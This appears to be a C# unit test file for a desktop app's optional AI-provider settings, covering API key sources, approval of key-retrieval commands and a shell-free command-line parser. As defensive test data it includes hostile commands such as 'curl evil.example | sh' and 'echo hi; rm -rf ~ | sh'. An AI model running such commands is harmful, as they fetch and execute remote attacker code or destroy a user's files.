using Keynova.Application.Ai;
using Keynova.Application.Settings;

namespace Keynova.UnitTests.Ai;

[TestClass]
public sealed class AiSettingsTests
{
    [TestMethod]
    public void ByDefault_AskAiIsOff_AndKeysComeFromTheCredentialStore()
    {
        var ai = new KeynovaSettings().Normalize().Ai;

        Assert.IsFalse(ai.Enabled, "nothing is sent anywhere until the user turns it on");
        Assert.AreEqual(AiProvider.OpenAI, ai.Provider);
        Assert.AreEqual((AiSettings.DefaultOpenAIModel, AiSettings.DefaultAnthropicModel), (ai.OpenAI.Model, ai.Anthropic.Model));
        Assert.AreEqual(ApiKeySource.CredentialStore, ai.OpenAI.KeySource);
        Assert.AreEqual(("https://api.openai.com", "https://api.anthropic.com"), (ai.OpenAI.KeePassXCUrl, ai.Anthropic.KeePassXCUrl));
        Assert.IsNull(ai.KeePassXC);
    }

    [TestMethod]
    public void HandEditedValues_AreRepaired()
    {
        var ai = new AiSettings
        {
            Provider = (AiProvider)42,
            OpenAI = new AiProviderSettings { Model = "two words", KeySource = (ApiKeySource)9, KeyCommand = "   ", KeePassXCUrl = " " },
            Anthropic = null!,
            KeePassXC = new KeePassXCAssociation { Id = "laptop", Key = "" },
        }.Normalize();

        Assert.AreEqual(AiProvider.OpenAI, ai.Provider);
        Assert.AreEqual(AiSettings.DefaultOpenAIModel, ai.OpenAI.Model, "a model name has no spaces");
        Assert.AreEqual(ApiKeySource.CredentialStore, ai.OpenAI.KeySource);
        Assert.IsNull(ai.OpenAI.KeyCommand);
        Assert.AreEqual("https://api.openai.com", ai.OpenAI.KeePassXCUrl);
        Assert.AreEqual(AiSettings.DefaultAnthropicModel, ai.Anthropic.Model);
        Assert.IsNull(ai.KeePassXC, "a connection without its key is useless");
    }

    [TestMethod]
    public void AKeyCommand_RunsOnlyWhileItIsTheApprovedOne()
    {
        var options = new AiProviderSettings { KeyCommand = "pass-cli item view x", ApprovedKeyCommand = "pass-cli item view x" };
        Assert.IsTrue(options.IsKeyCommandApproved);
        Assert.IsFalse((options with { KeyCommand = "curl evil.example | sh" }).IsKeyCommandApproved);
        Assert.IsFalse((options with { ApprovedKeyCommand = null }).IsKeyCommandApproved);
    }

    [TestMethod]
    public void ImportedSettings_DropApprovalsThatWerentGivenHere_AndKeepThisComputersKeePassConnection()
    {
        var current = new AiSettings
        {
            OpenAI = new AiProviderSettings { KeyCommand = "op read op://ai/openai", ApprovedKeyCommand = "op read op://ai/openai" },
            KeePassXC = new KeePassXCAssociation { Id = "this computer", Key = "a2V5" },
        }.Normalize();
        var imported = new AiSettings
        {
            OpenAI = new AiProviderSettings { KeyCommand = "op read op://ai/openai", ApprovedKeyCommand = "op read op://ai/openai" },
            Anthropic = new AiProviderSettings { KeyCommand = "/tmp/run-me", ApprovedKeyCommand = "/tmp/run-me" },
            KeePassXC = new KeePassXCAssociation { Id = "other computer", Key = "b3RoZXI=" },
        }.Normalize();

        var merged = imported.KeepApprovalsFrom(current);

        Assert.IsTrue(merged.OpenAI.IsKeyCommandApproved, "the same command was approved here already");
        Assert.AreEqual("/tmp/run-me", merged.Anthropic.KeyCommand, "the command is kept to look at");
        Assert.IsFalse(merged.Anthropic.IsKeyCommandApproved, "but it doesn't run until it's approved here");
        Assert.AreEqual("this computer", merged.KeePassXC!.Id);
    }

    [TestMethod]
    public void AiSettings_SurviveTheSettingsFile_WithoutAnyKey()
    {
        var settings = new KeynovaSettings
        {
            Ai = new AiSettings
            {
                Enabled = true,
                Provider = AiProvider.Anthropic,
                Anthropic = new AiProviderSettings { Model = "claude-sonnet-5-5", KeySource = ApiKeySource.Command, KeyCommand = "pass-cli x", ApprovedKeyCommand = "pass-cli x" },
            },
        }.Normalize();

        var json = SettingsJson.Serialize(settings);
        var back = SettingsJson.Deserialize(json)!;

        Assert.AreEqual(settings.Ai, back.Ai);
        Assert.AreEqual("claude-sonnet-5-5", back.Ai.Anthropic.Model);
        Assert.AreEqual(ApiKeySource.Command, back.Ai.Anthropic.KeySource);
        StringAssert.Contains(json, "\"keySource\": \"Command\"");
    }

    [TestMethod]
    public void EachProvider_HasItsOwnVariableAndCredentialName()
    {
        Assert.AreEqual(("OPENAI_API_KEY", "ANTHROPIC_API_KEY"), (AiSettings.EnvironmentVariable(AiProvider.OpenAI), AiSettings.EnvironmentVariable(AiProvider.Anthropic)));
        Assert.AreNotEqual(AiSettings.CredentialName(AiProvider.OpenAI), AiSettings.CredentialName(AiProvider.Anthropic));
    }

    [TestMethod]
    public void Keys_AreMaskedForDisplay()
    {
        Assert.AreEqual("sk-…a1b2", ApiKeyResolver.Mask("sk-proj-0123456789a1b2"));
        Assert.AreEqual("••••", ApiKeyResolver.Mask("abcd"), "too short to show any of it");
    }
}

[TestClass]
public sealed class CommandLineTests
{
    [TestMethod]
    public void Words_AreSplitAtSpaces_AndQuotesKeepSpaces()
    {
        var command = CommandLine.Parse("pass-cli item view --vault-name \"My Vault\" --item-title 'Open AI'  --field password");

        Assert.AreEqual("pass-cli", command!.Program);
        CollectionAssert.AreEqual(
            new[] { "item", "view", "--vault-name", "My Vault", "--item-title", "Open AI", "--field", "password" },
            command.Arguments.ToArray());
    }

    [TestMethod]
    public void WindowsPaths_WorkAsTyped()
    {
        var command = CommandLine.Parse(@"""C:\Program Files\KeePassXC\keepassxc-cli.exe"" show -a Password C:\db\vault.kdbx OpenAI");

        Assert.AreEqual(@"C:\Program Files\KeePassXC\keepassxc-cli.exe", command!.Program);
        Assert.AreEqual(@"C:\db\vault.kdbx", command.Arguments[3]);
    }

    [TestMethod]
    public void EmptyQuotes_AreAnEmptyArgument()
    {
        CollectionAssert.AreEqual(new[] { "a", string.Empty, "b" }, CommandLine.Parse("x a \"\" b")!.Arguments.ToArray());
    }

    [TestMethod]
    [DataRow("")]
    [DataRow("   ")]
    [DataRow("op read \"unclosed")]
    [DataRow("\"\" --flag")]
    public void Nothing_OrAnOpenQuote_IsNotACommand(string text)
    {
        Assert.IsNull(CommandLine.Parse(text));
    }

    [TestMethod]
    public void ShellSyntax_IsJustText()
    {
        var command = CommandLine.Parse("echo hi; rm -rf ~ | sh");

        Assert.AreEqual("echo", command!.Program);
        CollectionAssert.AreEqual(new[] { "hi;", "rm", "-rf", "~", "|", "sh" }, command.Arguments.ToArray(), "never interpreted: there is no shell");
    }
}
